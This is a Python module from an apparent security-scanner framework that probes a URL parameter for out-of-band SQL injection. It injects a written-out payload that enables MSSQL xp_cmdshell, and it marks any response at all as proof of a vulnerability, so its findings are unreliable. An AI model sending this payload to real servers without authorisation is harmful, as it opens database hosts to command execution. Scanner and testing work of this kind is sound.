# -*- coding: utf-8 -*-
"""
Axiom SQLi OOB Detector (SQL 注入外带检测算子 -- 非 OOB 核心)

Aimy ``tools.sqli_oob.SQLiOOB`` / ``check`` 的高保真迁移 -- 仅迁入**非 OOB 核心**:

  * ``OOB_PAYLOADS`` 数据目录 -> ``axiom.oracle.detectors._oob_payloads``
    (确定性冻结目录; Aimy 真实 payload 的冻结副本; 模板文本逐字节不变)
  * ``SQLiOOB.test_all()`` / ``test_xp_cmdshell()`` 的注入 ``sess`` HTTP 检测循环
  * ``check`` 薄工厂

物理网络 I/O 只是外围输入来源 -- 通过注入的 ``sess`` (Axiom canonical
HttpTransport 会话) 完成。模块内部不裸用 requests、不开 socket、不 spawn 进程、
不驱动浏览器、不拥有任何 OOB 监听器 / 并发 fan-out。

显式排除 (A4-NEXT14 边界, 整模块静态消失):
  * ``OOBListener`` / ``HTTPServer`` (自持第二传输)
  * ``threading`` daemon 线程
  * ``OOBHandler`` callback 接收器
  * 自我判决 (self-verdict): 本模块只产出 research signal
    (``vulnerable`` / ``type`` / ``evidence`` / ``vector`` / ``findings``),
    绝不写入 ``Verdict.CONFIRMED`` / ``PromotionGate`` / ``FindingRecord``。
    ``Verdict.CONFIRMED`` 仍由 ``PromotionGate.promote()`` 独占。

不变量: 检测循环 / payload 展开 / 响应判定 / 异常语义 全部保持与 Aimy 非 OOB
HTTP 路径一致; 不引入新 heuristic, 不引入新 false-positive 规则。
物理出口唯一: ``HttpTransport.request(...) -> ToolRequest -> CurlToolAdapter``。
"""
from __future__ import annotations

import urllib.parse
from typing import Dict, Optional

from axiom.utils.logging import get_logger

try:  # requests 为可选依赖: 仅用于导出 _Timeout 哨兵, 绝不裸用其发包
    import requests  # noqa: F401
except ImportError:  # pragma: no cover - requests unavailable
    requests = None


class _Timeout(Exception):
    """Fallback network-timeout sentinel when requests is unavailable."""


_TIMEOUT = getattr(requests, "Timeout", _Timeout) if requests is not None else _Timeout


class _NoOpSession:
    """Minimal placeholder used only when sess is None and requests is absent.

    Axiom 生产环境应注入真实传输层会话; 此占位对象仅保证模块在无 requests 时
    仍可导入, 且在 transport 缺失时 fail closed (不建真实 requests.Session)。
    """

    verify = False

    def get(self, url, timeout=None):
        raise RuntimeError("no network transport bound: inject a sess")

    def post(self, url, data=None, timeout=None):
        raise RuntimeError("no network transport bound: inject a sess")


from axiom.oracle.detectors._oob_payloads import OOB_PAYLOADS  # noqa: E402

logger = get_logger("sqli_oob")


def build_url(base_url: str, param: str, value: str) -> str:
    """Aimy tools.http_client.build_url 的等价实现 (纯函数, 无 I/O)。"""
    parsed = urllib.parse.urlparse(base_url)
    query = urllib.parse.parse_qs(parsed.query, keep_blank_values=True)
    query[param] = [value]
    new_query = urllib.parse.urlencode(query, doseq=True)
    return urllib.parse.ParseResult(
        parsed.scheme, parsed.netloc, parsed.path,
        parsed.params, new_query, parsed.fragment,
    ).geturl()


def _build_oob_url(base_url: str, param: str, value: str) -> str:
    """Aimy SQLiOOB 非 OOB 检测循环的原始 URL 展开逻辑 (纯函数, 无 I/O)。

    与 Aimy ``"%s%s%s=%s" % (url, sep, param, payload)`` 逐字节等价: 在既有
    URL 后追加 ``?param=value`` (已有 query 时用 ``&`` 连接)。保留 Aimy 非 OOB
    核心的原始行为, 不引入 build_url 的替换语义。
    """
    sep = "&" if "?" in base_url else "?"
    return "%s%s%s=%s" % (base_url, sep, param, value)


class SQLiOOB:
    """Aimy SQLiOOB 的非 OOB 核心 (注入 sess 的 HTTP/SQLi 检测循环)。

    构造函数不再接受 ``requests.Session`` fallback: ``sess=None`` 时按
    ``sql_injection`` 范式 fail closed 为 ``_NoOpSession`` (不建真实 Session)。
    所有出网仅经注入的 ``sess.get(...)`` -> canonical HttpTransport 边。
    """

    def __init__(self, sess: Optional[object] = None, timeout: float = 10.0):
        if sess is None:
            # CONTRACTED_ADAPTATION: A4-NEXT14 removed the real-network
            # requests.Session() fallback. Transport absent -> fail closed via
            # NoOpSession (no socket), mirroring sql_injection._NoOpSession.
            sess = _NoOpSession()
        self.sess = sess
        self.timeout = timeout

    def _send(self, url: str, param: str, payload: str):
        """经注入 sess 发单次 GET; 异常语义与 Aimy 非 OOB 路径保持一致。"""
        try:
            return self.sess.get(_build_oob_url(url, param, payload), timeout=self.timeout)
        except Exception as e:  # pragma: no cover - defensive, mirrors Aimy
            logger.debug("oob test %s: %s", payload[:20], e)
            return None

    def test_all(self, url: str, param: str, oob_domain: str) -> Dict:
        """对每条 OOB payload 经注入 sess 发 GET, 命中即记 finding。"""
        result = {
            "vulnerable": False,
            "type": "oob",
            "evidence": [],
            "vector": None,
            "findings": [],
        }
        for payload_type, tpl in OOB_PAYLOADS.items():
            payload = tpl % oob_domain
            r = self._send(url, param, payload)
            if r is not None:
                result["vulnerable"] = True
                result["findings"].append({"type": payload_type, "payload": payload[:50]})
                result["evidence"].append("oob: %s (%s)" % (payload_type, payload[:40]))
                if result["vector"] is None:
                    result["vector"] = payload
        return result

    def test_xp_cmdshell(self, url: str, param: str, oob_domain: str) -> Dict:
        """先启用 xp_cmdshell 再探测 (非 OOB HTTP 检测循环)。"""
        result = {
            "vulnerable": False,
            "type": "oob_xp_cmdshell",
            "evidence": [],
            "vector": None,
            "findings": [],
        }
        enable_cmds = [
            "EXEC sp_configure 'show advanced options', 1; RECONFIGURE; "
            "EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;",
        ]
        for cmd in enable_cmds:
            r = self._send(url, param, cmd)
            if r is not None:
                result["findings"].append({"cmd": cmd[:40]})
                result["evidence"].append("xp_cmdshell enable: %s" % cmd[:40])
        test_payload = OOB_PAYLOADS["mssql_xp_cmdshell"] % oob_domain
        r = self._send(url, param, test_payload)
        if r is not None:
            result["vulnerable"] = True
            result["findings"].append({"xp_cmdshell": test_payload[:40]})
            result["evidence"].append("xp_cmdshell probe: %s" % test_payload[:40])
            if result["vector"] is None:
                result["vector"] = test_payload
        return result


def check(url: str, param: str, oob_domain: str = "oob.local",
          sess: Optional[object] = None, timeout: float = 10.0) -> Dict:
    """Aimy ``check`` 的薄工厂 -> test_all (非 OOB 核心入口)。

    ``sess`` 缺省为 ``None`` 时 fail closed (_NoOpSession, 不建真实 Session)。
    物理出口唯一: ``sess.get(...)`` -> HttpTransport.request -> CurlToolAdapter。
    """
    oob = SQLiOOB(sess, timeout)
    return oob.test_all(url, param, oob_domain)
